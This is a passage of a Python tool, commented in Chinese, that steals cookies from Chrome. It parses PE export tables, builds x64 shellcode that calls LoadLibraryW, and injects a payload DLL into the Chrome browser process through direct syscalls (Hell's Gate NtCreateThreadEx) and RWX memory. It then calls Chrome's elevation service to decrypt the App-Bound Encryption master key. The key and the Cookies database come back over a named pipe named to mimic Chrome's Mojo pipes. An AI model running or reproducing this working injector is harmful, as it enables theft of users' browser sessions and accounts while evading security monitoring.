    # 对于 PE32+（64位）：Magic=0x20B，OptionalHeader结构偏移112处是ExportDir.VirtualAddress
    export_rva, = struct.unpack_from("<I", dll_data, e_lfanew + 24 + 112)
    if not export_rva:
        return 0   # 没有导出目录

    # ── Section Table 起始偏移 ────────────────────────────────────────────────
    # Section Table 紧跟在 Optional Header 之后
    sect_off = e_lfanew + 24 + opt_hdr_sz

    # ── 辅助函数：将 RVA 转换为文件偏移（raw offset）─────────────────────────
    def rva_to_off(rva):
        """
        RVA（Relative Virtual Address）是相对于 DLL 加载基址的偏移。
        但我们操作的是磁盘上的原始文件，不是加载到内存的映像。
        这两者的布局不同（内存中会对齐到页边界，文件中对齐到扇区）。
        需要通过节表（Section Table）做 RVA → 文件偏移 的转换。

        每个节的布局（IMAGE_SECTION_HEADER，40字节）：
          +0:  Name[8]（节名，如 ".text"）
          +8:  VirtualSize
          +12: VirtualAddress  ← 节的起始 RVA
          +16: SizeOfRawData
          +20: PointerToRawData ← 节在文件中的起始偏移
          ... 其他字段
        """
        for i in range(num_sections):
            o = sect_off + i * 40          # 每个 Section Header 占 40 字节
            # 读取该节的：VirtualAddress, VirtualSize, RawOffset
            vaddr, vsize, rawoff = struct.unpack_from("<III", dll_data, o + 12)
            # 检查 rva 是否在此节的 [vaddr, vaddr+vsize) 范围内
            if vaddr <= rva < vaddr + vsize:
                # 文件偏移 = 节的文件起始偏移 + (rva - 节的起始RVA)
                return rawoff + (rva - vaddr)
        return 0   # 找不到对应节

    # ── 定位导出目录 ──────────────────────────────────────────────────────────
    exp_off = rva_to_off(export_rva)
    if not exp_off:
        return 0

    # ── 读取导出目录关键字段 ──────────────────────────────────────────────────
    # IMAGE_EXPORT_DIRECTORY:
    num_names, = struct.unpack_from("<I", dll_data, exp_off + 24)   # NumberOfNames
    names_rva, = struct.unpack_from("<I", dll_data, exp_off + 32)   # AddressOfNames（RVA数组）
    ords_rva,  = struct.unpack_from("<I", dll_data, exp_off + 36)   # AddressOfNameOrdinals（序号数组）
    funcs_rva, = struct.unpack_from("<I", dll_data, exp_off + 28)   # AddressOfFunctions（地址数组）

    name_b = name.encode()   # 目标函数名转为字节串（ASCII）

    # ── 遍历导出名字表，查找目标函数 ─────────────────────────────────────────
    for i in range(num_names):
        # AddressOfNames[i] 是第 i 个函数名字符串的 RVA
        nrva, = struct.unpack_from("<I", dll_data, rva_to_off(names_rva) + i*4)
        noff  = rva_to_off(nrva)   # 转换为文件偏移
        # 读取函数名（长度 = 目标名长度 + 1 个 null 终止符）
        n = dll_data[noff : noff + len(name_b) + 1]

        if n == name_b + b'\x00':   # 名字匹配（含null终止符）
            # 从 AddressOfNameOrdinals[i] 获取序号（2字节）
            ord_, = struct.unpack_from("<H", dll_data, rva_to_off(ords_rva) + i*2)
            # 用序号索引 AddressOfFunctions[ord]，得到函数的 RVA
            frva, = struct.unpack_from("<I", dll_data, rva_to_off(funcs_rva) + ord_*4)
            return frva   # 返回函数 RVA

    return 0   # 函数名不在导出表中


# ══════════════════════════════════════════════════════════════════════════════
# 函数 5：build_loadlib_shellcode() —— 构建 LoadLibraryW 调用 shellcode
# ══════════════════════════════════════════════════════════════════════════════
def build_loadlib_shellcode(dll_path_remote: int, load_lib_addr: int,
                             result_slot_remote: int,
                             get_last_error_addr: int) -> bytes:
    """
    构建在 Chrome 进程中运行的 shellcode，功能：
        1. 调用 LoadLibraryW(dllPath) 加载 payload_dll.dll
        2. 将返回的 hModule（64位地址）写入 result_slot_remote 共享内存
        3. 调用 GetLastError() 获取错误码，写入 result_slot_remote+8

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【为什么用 sub rsp,0x28（影子空间），但不用 and rsp,-16（栈对齐）？】

    x64 Windows ABI（Microsoft x64 调用约定）规定：
      - 调用者在调用函数前必须为前4个参数预留 32 字节"影子空间"（shadow space）
        即使参数通过寄存器传递，这 32 字节也必须分配，被调用者可能用来溢出寄存器参数
      - 调用 call 指令前，rsp 必须对齐到 16 字节边界
        call 指令会把 8 字节返回地址压栈，使 rsp 偏移变为 8 字节对齐
        所以在 sub rsp, 0x28 前 rsp 通常是 16-byte 对齐的，
        sub 0x28 = 减去 40 字节，40 mod 16 = 8，rsp 变为 8-byte 对齐，
        加上 call 压入的 8 字节返回地址，进入 LoadLibraryW 时 rsp 正好 16-byte 对齐

    【为什么不能用 and rsp,-16 做对齐？】

    and rsp, -16 是常见的"强制对齐"手法，它会把 rsp 的低4位清零。
    但是：NtCreateThreadEx 创建的线程，系统已经为我们分配了合法的栈，
    并设置了正确的 rsp 初始值。
    如果我们强行对齐 rsp，可能让 rsp 跳过系统分配的栈帧，
    导致 NtCreateThreadEx 的内核代码在清理线程时访问错误地址，
    最终引发崩溃或访问违规。
    简而言之：线程入口函数不应该修改 rsp 的 16-byte 对齐，只需遵守 ABI 预留影子空间即可。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【为什么把 64 位结果存入共享内存（而不用 GetExitCodeThread）？】

    GetExitCodeThread() 只能返回线程的 32 位退出码。
    但 HMODULE（模块句柄）在 64 位系统上是 64 位地址（如 0x7FF8A0B00000），
    如果 LoadLibraryW 返回的 hModule 超过 32 位范围，
    GetExitCodeThread 只会给出低 32 位，高 32 位丢失，地址就是错误的。

    解决方案：让 shellcode 把 rax（64位 hModule）直接写入
    我们预先在远程进程分配的共享内存区，然后用 ReadProcessMemory 读回 8 字节。
    这样可以完整保留 64 位地址。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【x64 机器码字节详解】

    48 83 EC 28       sub  rsp, 0x28
                      预留 40 字节：32字节影子空间 + 8字节对齐填充

    48 B9 [8字节]     mov  rcx, <dll_path_remote>
                      rcx = 第一个参数（DLL 路径的远程地址）
                      LoadLibraryW(LPCWSTR lpLibFileName) 参数在 rcx

    48 B8 [8字节]     mov  rax, <load_lib_addr>
                      rax = LoadLibraryW 的绝对地址

    FF D0             call rax
                      调用 LoadLibraryW，返回值（HMODULE）在 rax

    48 83 C4 28       add  rsp, 0x28
                      恢复 rsp（call 后 rsp 已自动恢复，这里是取消我们的sub）

    49 BB [8字节]     mov  r11, <result_slot_remote>
                      r11 = 共享内存 slot 的远程地址

    49 89 03          mov  [r11], rax
                      将 hModule（64位）写入 slot（完整 8 字节）

    C3                ret
                      线程函数返回，NtCreateThreadEx 将以 rax 作为线程退出码

    参数说明：
        dll_path_remote     — Chrome 进程中 DLL 路径字符串的地址
        load_lib_addr       — 本进程中 LoadLibraryW 的地址（两进程共享相同地址，
                              因为 kernel32.dll 在所有进程中加载到相同地址—— ASLR 作用于基址，
                              但同一 Windows 会话内所有进程 kernel32 基址相同）
        result_slot_remote  — Chrome 进程中用于写回 hModule 的 8 字节槽的地址
        get_last_error_addr — GetLastError 的地址（用于调试，存入 slot+8）

    返回：
        bytes — 可直接注入到 Chrome 进程并执行的 shellcode
    """
    sc = bytearray()

    # sub rsp, 0x28 — 分配影子空间 (40 = 32 shadow + 8 alignment)
    sc += b'\x48\x83\xec\x28'

    # mov rcx, <dll_path_remote> — 设置 LoadLibraryW 的参数
    sc += b'\x48\xb9' + struct.pack('<Q', dll_path_remote)

    # mov rax, <load_lib_addr> — 加载函数地址到 rax
    sc += b'\x48\xb8' + struct.pack('<Q', load_lib_addr)

    # call rax — 执行 LoadLibraryW，返回值（hModule 或 NULL）在 rax
    sc += b'\xff\xd0'

    # add rsp, 0x28 — 恢复栈指针（撤销之前的 sub rsp, 0x28）
    sc += b'\x48\x83\xc4\x28'

    # mov r11, <result_slot_remote> — r11 指向共享内存槽
    sc += b'\x49\xbb' + struct.pack('<Q', result_slot_remote)

    # mov [r11], rax — 将完整 64 位 hModule 写入共享内存
    # (r11 基址寻址，偏移0，写 8 字节)
    sc += b'\x49\x89\x03'

    # push rax — 临时保存 hModule（准备调用 GetLastError）
    sc += b'\x50'

    # mov rax, <get_last_error_addr>
    sc += b'\x48\xb8' + struct.pack('<Q', get_last_error_addr)

    # call rax — 调用 GetLastError()，返回值（DWORD）在 rax
    sc += b'\xff\xd0'

    # 注意：下面这行原本写错了（用 rbx 存 error），这里是修正版：
    # mov [r11+8], rax — 将错误码写入 slot+8（方便调试时读取）
    sc += b'\x49\x89\x43\x08'

    # pop rax — 恢复 hModule 到 rax（ret 后 NtCreateThreadEx 会用 rax 作退出码）
    sc += b'\x58'

    # ret — 线程函数返回
    sc += b'\xc3'

    return bytes(sc)


# ══════════════════════════════════════════════════════════════════════════════
# 主函数：main()
# ══════════════════════════════════════════════════════════════════════════════
def main():
    """
    完整的注入流程入口：
        初始化 → 定位Chrome → 读取加密密钥 → 注入DLL → 等待管道数据 → 解密Cookie
    """
    # ══════════════════════════════════════════════════════════════════════════
    # 解析命令行参数
    # ══════════════════════════════════════════════════════════════════════════
    parser = argparse.ArgumentParser(
        description="Chrome ABE Cookie 解密器",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument(
        "-d", "--domain",
        default=None,
        metavar="DOMAIN",
        help="域名过滤关键词（例如 threatbook）；不指定则导出全部 cookie",
    )
    parser.add_argument(
        "-o", "--output",
        default=OUT_JSON,
        metavar="PATH",
        help=f"输出 JSON 路径（默认: {OUT_JSON}）",
    )
    args = parser.parse_args()
    domain_filter = args.domain   # None 表示不过滤
    out_path      = args.output

    print("[*] Pure Python Chrome ABE 注入器 启动")

    # ══════════════════════════════════════════════════════════════════════════
    # 步骤 0：初始化直接系统调用（Hell's Gate）
    # ══════════════════════════════════════════════════════════════════════════
    NtCreateThreadEx = init_direct_syscall()
    # NtCreateThreadEx 现在是一个 ctypes 可调用对象，
    # 调用时会通过我们的 trampoline 直接执行 syscall 指令

    # ══════════════════════════════════════════════════════════════════════════
    # 步骤 1：定位 Chrome 浏览器主进程
    # ══════════════════════════════════════════════════════════════════════════
    chrome_pid = find_chrome_browser_pid()
    if not chrome_pid:
        sys.exit("[!] Chrome 未运行，请先启动 Chrome 浏览器")
    print(f"[+] Chrome Browser PID: {chrome_pid}")

    # ══════════════════════════════════════════════════════════════════════════
    # 步骤 2：读取加密密钥
    # ══════════════════════════════════════════════════════════════════════════
    enc_key = read_enc_key()
    print(f"[+] 加密密钥: {len(enc_key)} 字节")

    # ══════════════════════════════════════════════════════════════════════════
    # 步骤 3：加载 payload DLL 到本进程（仅为读取其内容和解析PE）
    # ══════════════════════════════════════════════════════════════════════════
    with open(PAYLOAD_DLL, "rb") as f:
        dll_data = f.read()
    print(f"[+] Payload DLL: {len(dll_data)} 字节")

    # ── 将 DLL 写入临时文件（Chrome 需要从文件系统路径加载）─────────────────
    # 为什么用唯一文件名？避免与已有文件冲突，且可以在完成后清理
    tmp_buf  = ctypes.create_unicode_buffer(512)
    k32.GetTempPathW(512, tmp_buf)          # 获取临时目录路径

    # 将短路径扩展为长路径（避免 LoadLibraryW 对长/短路径的混淆）
    long_buf = ctypes.create_unicode_buffer(512)
    k32.GetLongPathNameW(tmp_buf.value, long_buf, 512)
    tmp_dir = long_buf.value or tmp_buf.value

    # 唯一文件名：进程ID + 系统滴答计数（毫秒级，确保不冲突）
    tmp_name = f"crdec_py_{os.getpid()}_{k32.GetTickCount()}.dll"
    tmp_path = os.path.join(tmp_dir, tmp_name)

    with open(tmp_path, "wb") as f:
        f.write(dll_data)
    print(f"[+] Payload 写入临时文件: {tmp_path}")

    # ══════════════════════════════════════════════════════════════════════════
    # 步骤 4：创建命名管道（NULL DACL，允许任意进程连接）
    # ══════════════════════════════════════════════════════════════════════════
    #
    # 管道名称格式：\\.\pipe\mojo.<BrowserPID>.<PythonPID>.<随机16进制>.chrome
    # 这个格式模仿 Chrome Mojo IPC 管道的命名约定，有助于伪装
    pipe_name = (
        f"\\\\.\\pipe\\mojo.{chrome_pid}.{os.getpid()}."
        f"{k32.GetTickCount()&0xFFFF:04X}.chrome"
    )

    # ── 创建 NULL DACL 安全描述符 ────────────────────────────────────────────
    #
    # 【为什么需要 NULL DACL？】
    # 本 Python 脚本以管理员权限运行（高完整性级别）。
    # Chrome Browser Process 通常以普通用户权限运行（中完整性级别）。
    # 默认情况下，高完整性进程创建的对象不允许低完整性进程访问。
    # 通过设置 NULL DACL（空访问控制列表），允许所有人（包括 Chrome）连接管道。
    # 注意：NULL DACL ≠ 空 DACL（空 DACL 拒绝所有人，NULL DACL 允许所有人）

    adv = ctypes.windll.advapi32

    class SECURITY_DESCRIPTOR(ctypes.Structure):
        _fields_ = [
            ("Revision", wt.BYTE),   # 必须为 1
            ("Sbz1",     wt.BYTE),
            ("Control",  wt.WORD),
            ("Owner",    c_void_p),
            ("Group",    c_void_p),
            ("Sacl",     c_void_p),  # 系统 ACL（审计用）
            ("Dacl",     c_void_p),  # 可以访问控制列表（NULL = 允许所有人）
        ]

    sd = SECURITY_DESCRIPTOR()
    # 初始化安全描述符（设置 Revision = 1，其余清零）
    adv.InitializeSecurityDescriptor(byref(sd), 1)
    # 设置 NULL DACL：bDaclPresent=True 且 pDacl=NULL
    # 这告诉系统 DACL 存在，但它是 NULL，即不受限制
    adv.SetSecurityDescriptorDacl(byref(sd), True, None, False)

    class SECURITY_ATTRIBUTES(ctypes.Structure):
        _fields_ = [
            ("nLength",              wt.DWORD),
            ("lpSecurityDescriptor", c_void_p),  # 指向上面的 sd
            ("bInheritHandle",       wt.BOOL),   # False = 子进程不继承此句柄
        ]

    sa = SECURITY_ATTRIBUTES(
        ctypes.sizeof(SECURITY_ATTRIBUTES),
        ctypes.addressof(sd),   # 注意：用 addressof 而非 byref（后者是临时引用）
        False
    )

    # ── 创建命名管道 ──────────────────────────────────────────────────────────
    hPipe = k32.CreateNamedPipeW(
        pipe_name,                                 # 管道名称
        FILE_FLAG_OVERLAPPED | PIPE_ACCESS_INBOUND,  # 异步 + 入站方向
        PIPE_TYPE_BYTE | PIPE_WAIT,                # 字节流 + 同步读
        1,           # 最大实例数（只需要 Chrome DLL 连一次）
        0,           # 输出缓冲区大小（0 = 系统默认）
        8*1024*1024, # 输入缓冲区大小（8MB，能容纳大 Cookies DB）
        0,           # 默认等待超时（50ms）
        byref(sa)    # 安全描述符（NULL DACL）
    )
    if hPipe == wt.HANDLE(-1).value:
        sys.exit(f"[!] CreateNamedPipe 失败，错误码: {k32.GetLastError()}")
    print(f"[+] 命名管道创建成功: {pipe_name}")

    # ══════════════════════════════════════════════════════════════════════════
    # 步骤 5：以 PROCESS_ALL_ACCESS 打开 Chrome 进程
    # ══════════════════════════════════════════════════════════════════════════
    k32.OpenProcess.restype = wt.HANDLE
    hProc = k32.OpenProcess(PROCESS_ALL_ACCESS, False, chrome_pid)
    if not hProc:
        sys.exit(f"[!] OpenProcess 失败，错误码: {k32.GetLastError()}")

    # ══════════════════════════════════════════════════════════════════════════
    # 步骤 6：在 Chrome 进程中分配数据内存，写入注入参数
    # ══════════════════════════════════════════════════════════════════════════
    #
    # 【远程内存布局（remote_data 区域）】
    # ┌────────────────────────────────────────────────────────────────────┐
    # │ [0]         DLL 路径字符串（UTF-16LE，含 null 终止，约 260 * 2 字节）│
    # │ [+path_len] 管道名称字符串（UTF-16LE，含 null 终止，约 120 * 2 字节）│
    # │ [+pipe_len] 加密密钥长度（4 字节 DWORD，小端序）                   │
    # │ [+4]        加密密钥数据（enc_key_len 字节）                        │
    # │ [+0x100填充]                                                        │
    # │ [末尾]      hModule 槽（8 字节）：Stage1 shellcode 将 LoadLibraryW │
    # │             返回的 hModule 写在这里，我们再用 ReadProcessMemory 读回 │
    # │ [+8]        GetLastError 槽（8 字节）：LoadLibraryW 失败时的错误码  │
    # └────────────────────────────────────────────────────────────────────┘

    # 编码各字段为二进制
    dll_path_bytes  = (tmp_path + "\x00").encode("utf-16-le")   # Unicode DLL 路径
    pipe_name_bytes = (pipe_name + "\x00").encode("utf-16-le")  # Unicode 管道名
    enc_key_block   = struct.pack("<I", len(enc_key)) + enc_key  # [长度(4B)][密钥数据]

    HMODULE_SLOT_SIZE = 16  # 8字节 hModule + 8字节 GetLastError

    # 总大小 + 0x100 填充（确保各字段之间有间距，防止越界）
    total_data = (
        len(dll_path_bytes) + len(pipe_name_bytes) +
        len(enc_key_block) + HMODULE_SLOT_SIZE + 0x100
    )

    # ── 在 Chrome 进程分配 PAGE_READWRITE 内存（数据区）─────────────────────
    k32.VirtualAllocEx.restype = c_void_p
    remote_data = k32.VirtualAllocEx(
        hProc, None, total_data,
        MEM_COMMIT_RESERVE, PAGE_READWRITE   # 只需读写，不需执行
    )
    if not remote_data:
        sys.exit(f"[!] VirtualAllocEx(数据区) 失败，错误码: {k32.GetLastError()}")

    # ── 按顺序写入各字段 ──────────────────────────────────────────────────────
    written = ctypes.c_size_t(0)   # WriteProcessMemory 的输出参数（实际写入字节数）
    off = 0

    def write_remote(data, offset):
        """向 remote_data+offset 处写入 data，返回新的偏移量"""
        k32.WriteProcessMemory(
            hProc,
            vp(remote_data + offset),
            data,
            len(data),
            byref(written)
        )
        return offset + len(data)

    off = write_remote(dll_path_bytes,  off)   # 写入 DLL 路径

    # 记录管道名称的远程地址（Stage 2 将此地址传给 PayloadEntry 作为参数）
    remote_pipe_name = remote_data + off
    off = write_remote(pipe_name_bytes, off)   # 写入管道名称

    off = write_remote(enc_key_block,   off)   # 写入加密密钥块

    # hModule 槽的地址（填充对齐到 0x100 边界后）
    remote_hmodule_slot = remote_data + off    # Stage1 shellcode 将在此写入结果

    print(f"  remote_data=0x{remote_data:016X}")
    print(f"  remote_pipe_name=0x{remote_pipe_name:016X}")
    print(f"  remote_hmodule_slot=0x{remote_hmodule_slot:016X}")

    # ══════════════════════════════════════════════════════════════════════════
    # 步骤 7（Stage 1）：注入 LoadLibraryW shellcode，加载 payload DLL
    # ══════════════════════════════════════════════════════════════════════════
    #
    # 获取 kernel32.dll 中 LoadLibraryW 的地址
    # 【为什么在本进程获取地址就能在 Chrome 进程用？】
    # Windows ASLR（地址空间随机化）以 DLL 为单位随机化，
    # 但在同一 Windows 会话（boot session）内，
    # 同一个 DLL 在所有进程中加载到相同的基址（shared ASLR）。
    # 所以本进程的 LoadLibraryW 地址与 Chrome 进程中的地址相同。
    k32.GetModuleHandleW.restype  = ctypes.c_void_p
    k32.GetProcAddress.restype    = ctypes.c_void_p
    k32.GetProcAddress.argtypes   = [ctypes.c_void_p, ctypes.c_char_p]
    hK32          = k32.GetModuleHandleW("kernel32.dll")
    load_lib_addr = k32.GetProcAddress(hK32, b"LoadLibraryW")
    gle_addr      = k32.GetProcAddress(hK32, b"GetLastError")
    print(f"[*] LoadLibraryW @ 0x{load_lib_addr:016X}")

    # ── 构建 Stage 1 shellcode（LoadLibrary + 存储结果）─────────────────────
    # 注意：main() 中内联版本比 build_loadlib_shellcode() 稍简洁
    # 仅做 sub rsp,0x28 + call LoadLibraryW + 存结果 + ret
    # 不做 and rsp,-16，原因见 build_loadlib_shellcode 函数注释
    sc = bytearray()
    sc += b'\x48\x83\xec\x28'                                    # sub  rsp, 0x28（影子空间）
    sc += b'\x48\xb9' + struct.pack('<Q', remote_data)           # mov  rcx, <dllPath>
    sc += b'\x48\xb8' + struct.pack('<Q', load_lib_addr)         # mov  rax, LoadLibraryW
    sc += b'\xff\xd0'                                             # call rax
    sc += b'\x48\x83\xc4\x28'                                    # add  rsp, 0x28
    sc += b'\x49\xbb' + struct.pack('<Q', remote_hmodule_slot)   # mov  r11, <slot地址>
    sc += b'\x49\x89\x03'                                        # mov  [r11], rax（存 hModule）
    sc += b'\xc3'                                                 # ret
    sc = bytes(sc)

    # ── 在 Chrome 进程分配 PAGE_EXECUTE_READWRITE 内存（shellcode 区）────────
    k32.VirtualAllocEx.restype = c_void_p
    remote_sc = k32.VirtualAllocEx(
        hProc, None, len(sc) + 0x10,
        MEM_COMMIT_RESERVE, PAGE_EXECUTE_READWRITE   # 必须可执行！
    )
    if not remote_sc:
        sys.exit(f"[!] VirtualAllocEx(shellcode) 失败，错误码: {k32.GetLastError()}")

    # 写入 shellcode
    k32.WriteProcessMemory(hProc, vp(remote_sc), sc, len(sc), byref(written))
    print(f"[*] Stage 1: shellcode @ 0x{remote_sc:016X}")

    # ── 通过直接系统调用 NtCreateThreadEx 在 Chrome 进程中启动线程 ───────────
    # 参数说明：
    #   hT1                    — 输出句柄（用 ctypes.addressof 取指针）
    #   0x1FFFFF               — THREAD_ALL_ACCESS（所有线程权限）
    #   None                   — ObjectAttributes（NULL）
    #   hProc                  — 目标进程句柄
    #   remote_sc              — 线程入口地址（shellcode 起始）
    #   None                   — 参数（NULL，shellcode 通过嵌入地址自给）
    #   0                      — CreateFlags（0=立即运行，不挂起）
    #   0, 0, 0                — ZeroBits, StackSize, MaximumStackSize（全默认）
    #   None                   — AttributeList（NULL）
    #
    # 【为什么用 ctypes.c_void_p(0) + ctypes.addressof() 而非 wt.HANDLE()？】
    # NtCreateThreadEx 的第一个参数是 PHANDLE（指向 HANDLE 的指针）。
    # 我们需要传递一个"指向 hT1 的地址"，让内核把新线程句柄写入 hT1。
    # ctypes.c_void_p(0) 创建一个 c_void_p 变量（初始值0）。
    # ctypes.addressof(hT1) 返回 hT1 变量在 Python 堆上的内存地址。
    # 这样内核就能写入正确位置，我们之后通过 hT1.value 读取句柄值。
    # 如果用 wt.HANDLE() 并传 byref(hT1)，ctypes 会把 byref 包装为指针，
    # 但 WINFUNCTYPE 中第一个参数是 c_void_p（非引用类型），可能导致不一致。
    hT1 = ctypes.c_void_p(0)
    ns = NtCreateThreadEx(
        ctypes.addressof(hT1),  # PHANDLE：指向 hT1 的指针（内核写入线程句柄）
        0x1FFFFF,               # DesiredAccess：THREAD_ALL_ACCESS
        None,                   # ObjectAttributes：NULL
        hProc,                  # ProcessHandle：Chrome 进程句柄
        remote_sc,              # StartRoutine：shellcode 地址
        None,                   # Argument：NULL（shellcode 自己包含所有地址）
        0,                      # CreateFlags：0=立即运行
        0, 0, 0,                # ZeroBits, StackSize, MaximumStackSize
        None                    # AttributeList：NULL
    )
    print(f"  NtCreateThreadEx 返回: 0x{ns&0xFFFFFFFF:08X}")
    if ns != 0:
        sys.exit("[!] Stage 1 创建线程失败")

    # 等待 shellcode 线程完成（最多 8 秒）
    k32.WaitForSingleObject(hT1.value, 8000)

    # 获取线程退出码（注意：这里只是 32 位，无法获取完整 64 位 hModule）
    exit_code = wt.DWORD(0)
    k32.GetExitCodeThread(hT1.value, byref(exit_code))
    k32.CloseHandle(hT1.value)

    # 释放 shellcode 内存（不再需要）
    k32.VirtualFreeEx(hProc, vp(remote_sc), 0, MEM_RELEASE)
    print(f"  线程退出码: 0x{exit_code.value:08X}")

    # ── 从共享内存槽读取完整 64 位 hModule ────────────────────────────────────
    hmod_buf = (ctypes.c_byte * 8)()   # 8 字节缓冲
    k32.ReadProcessMemory(
        hProc,
        vp(remote_hmodule_slot),
        hmod_buf,
        8,
        byref(written)
    )
    hModule64, = struct.unpack("<Q", bytes(hmod_buf))   # 小端 QWORD 解包
    print(f"[+] DLL 已加载，hModule = 0x{hModule64:016X}")

    if not hModule64:
        sys.exit("[!] LoadLibraryW 返回 NULL，DLL 加载失败（检查日志文件）")

    # ══════════════════════════════════════════════════════════════════════════
    # 步骤 8（Stage 2）：调用 PayloadEntry，执行实际的 ABE 解密
    # ══════════════════════════════════════════════════════════════════════════
    #
    # 计算 PayloadEntry 在 Chrome 进程中的实际地址：
    #   实际地址 = hModule（DLL 加载基址）+ PayloadEntry 的 RVA
    #
    # 【为什么 payload_dll.dll 必须已加载才能调用 PayloadEntry？】
    # PayloadEntry 的代码在 DLL 的 .text 节中，DLL 加载后才映射到内存。
    # 另外，DLL 加载时会执行 DllMain(DLL_PROCESS_ATTACH)，
    # 完成必要的初始化（COM、日志等）。
    # 如果不先 LoadLibraryW，PayloadEntry 地址无效，调用会崩溃。
    rva = get_export_rva(dll_data, "PayloadEntry")
    if not rva:
        sys.exit("[!] 在 payload_dll.dll 中未找到 PayloadEntry 导出")

    payload_entry = hModule64 + rva
    print(f"[*] Stage 2: PayloadEntry @ 0x{payload_entry:016X} (RVA=0x{rva:08X})")

    # ── 创建第二个线程，执行 PayloadEntry ────────────────────────────────────
    #
    # NtCreateThreadEx 的 StartRoutine 参数 = PayloadEntry 地址
    # Argument 参数 = remote_pipe_name（远程进程中管道名称字符串的地址）
    #
    # PayloadEntry 收到此参数后：
    #   1. 从参数地址+0 读取管道名称（Unicode）
    #   2. 从参数地址+len(pipeName)+sizeof(DWORD) 读取 encKeyLen 和 encKeyBytes
    #   3. 调用 CoCreateInstance(CLSID_Elevator) 获取 IElevator2 接口
    #   4. 调用 IElevator2::DecryptData 解密 ABE 密钥
    #   5. 连接命名管道，发送 [HR][keyLen][key][cookiesLen][cookiesData]
    hT2 = ctypes.c_void_p(0)
    ns2 = NtCreateThreadEx(
        ctypes.addressof(hT2),   # 输出：新线程句柄
        0x1FFFFF,                # THREAD_ALL_ACCESS
        None,                    # ObjectAttributes：NULL
        hProc,                   # 目标进程：Chrome
        payload_entry,           # 入口：PayloadEntry RVA + hModule 基址
        remote_pipe_name,        # 参数：管道名称的远程地址
        0, 0, 0, 0,              # 默认值
        None
    )
    print(f"  NtCreateThreadEx 返回: 0x{ns2&0xFFFFFFFF:08X}")
    if ns2 != 0:
        sys.exit(f"[!] Stage 2 创建线程失败: 0x{ns2&0xFFFFFFFF:08X}")
    print("[+] PayloadEntry 线程已创建，等待数据...")

    # ══════════════════════════════════════════════════════════════════════════
    # 步骤 9：等待管道连接，读取数据
    # ══════════════════════════════════════════════════════════════════════════
    #
    # 使用 OVERLAPPED 异步等待，带 30 秒超时
    # Chrome 需要时间：DllMain 初始化 + CoCreateInstance + 句柄复制 + 读取 Cookies
    print("[*] 等待 Payload 数据（最多 30 秒）...")

    # 创建事件对象（用于 OVERLAPPED 等待）
    ov_event = k32.CreateEventW(None, True, False, None)

    class OVERLAPPED(ctypes.Structure):
        """Windows OVERLAPPED 结构，用于异步 I/O 操作"""
        _fields_ = [
            ("Internal",     ctypes.c_size_t),  # I/O 状态码（内核使用）
            ("InternalHigh", ctypes.c_size_t),  # 传输的字节数（内核使用）
            ("Offset",       wt.DWORD),         # 文件偏移低32位（管道不用）
            ("OffsetHigh",   wt.DWORD),         # 文件偏移高32位（管道不用）
            ("hEvent",       wt.HANDLE),        # 完成时触发的事件句柄
        ]

    o = OVERLAPPED()
    o.hEvent = ov_event   # 连接完成后，hEvent 会被设置（signaled）

    # 异步等待客户端（Chrome DLL）连接管道
    connected = k32.ConnectNamedPipe(hPipe, byref(o))
    err = k32.GetLastError()

    if not connected and err == ERROR_PIPE_CONNECTED:
        # 【竞争条件处理】
        # ERROR_PIPE_CONNECTED 意味着 Chrome DLL 在我们调用 ConnectNamedPipe
        # 之前已经连接上了。这完全正常，直接继续即可。
        wait_res = 0   # 视为"立即成功"
    else:
        # 正常情况：等待 DLL 连接（最多30秒）
        wait_res = k32.WaitForSingleObject(ov_event, 30000)

    k32.CloseHandle(ov_event)

    if wait_res != 0:
        sys.exit("[!] Payload 30秒内未连接管道，请检查 DLL 日志文件")

    # ── 管道读取辅助函数 ──────────────────────────────────────────────────────
    def read_pipe(n):
        """
        从命名管道精确读取 n 字节。
        由于 ReadFile 可能每次只返回部分数据（尤其是数据量大时），
        需要循环读取直到累计读够 n 字节。
        """
        buf   = bytearray(n)
        total = 0
        while total < n:
            chunk = (ctypes.c_byte * (n - total))()   # 剩余需要读取的字节数
            rd    = wt.DWORD(0)
            ok = k32.ReadFile(
                hPipe,
                chunk,
                n - total,
                byref(rd),
                None   # 同步读（非 OVERLAPPED）
            )
            if not ok or rd.value == 0:
                break   # 管道关闭或错误
            # 将 chunk 的字节复制到 buf（ctypes c_byte 范围是 -128~127，需 & 0xFF）
            for i in range(rd.value):
                buf[total + i] = chunk[i] & 0xFF
            total += rd.value
        return bytes(buf[:total])

    # ── 按协议格式读取数据：[HR(4)][keyLen(4)][key][cookiesLen(4)][cookies] ─
    hr_bytes  = read_pipe(4)
    hr_val, = struct.unpack("<I", hr_bytes)    # HRESULT（0 = S_OK）

    kl_bytes  = read_pipe(4)
    key_len,  = struct.unpack("<I", kl_bytes)  # AES 密钥长度（通常 32 字节）
    print(f"[*] Payload HRESULT: 0x{hr_val:08X}, 密钥长度: {key_len} 字节")

    master_key = b""
    if key_len > 0:
        master_key = read_pipe(key_len)   # 明文 AES-256 主密钥

    cl_bytes    = read_pipe(4)
    cookies_len, = struct.unpack("<I", cl_bytes)  # Cookies DB 大小
    print(f"[*] Cookies 数据: {cookies_len} 字节")

    cookies_data = b""
    if cookies_len > 0:
        cookies_data = read_pipe(cookies_len)   # SQLite 文件原始内容

    # ── 清理资源 ──────────────────────────────────────────────────────────────
    k32.CloseHandle(hPipe)
    k32.WaitForSingleObject(hT2.value, 3000)   # 等待 PayloadEntry 线程退出
    k32.CloseHandle(hT2.value)
    k32.VirtualFreeEx(hProc, vp(remote_data), 0, MEM_RELEASE)   # 释放远程内存
    k32.CloseHandle(hProc)

    try:
        os.remove(tmp_path)   # 清理临时 DLL 文件
    except Exception:
        pass

    # ── 验证结果 ──────────────────────────────────────────────────────────────
    if hr_val != 0 or not master_key:
        sys.exit(f"[!] DecryptData 失败，HRESULT: 0x{hr_val:08X}")

    print(f"[+] 主密钥（AES-256）: {master_key.hex()}")

    # ══════════════════════════════════════════════════════════════════════════
    # 步骤 10：保存密钥和 Cookies 数据库
    # ══════════════════════════════════════════════════════════════════════════

    # 保存 AES 主密钥（二进制，32字节）
    key_path = os.path.join(tempfile.gettempdir(), "abe_master_key_py.bin")
    with open(key_path, "wb") as f:
        f.write(master_key)
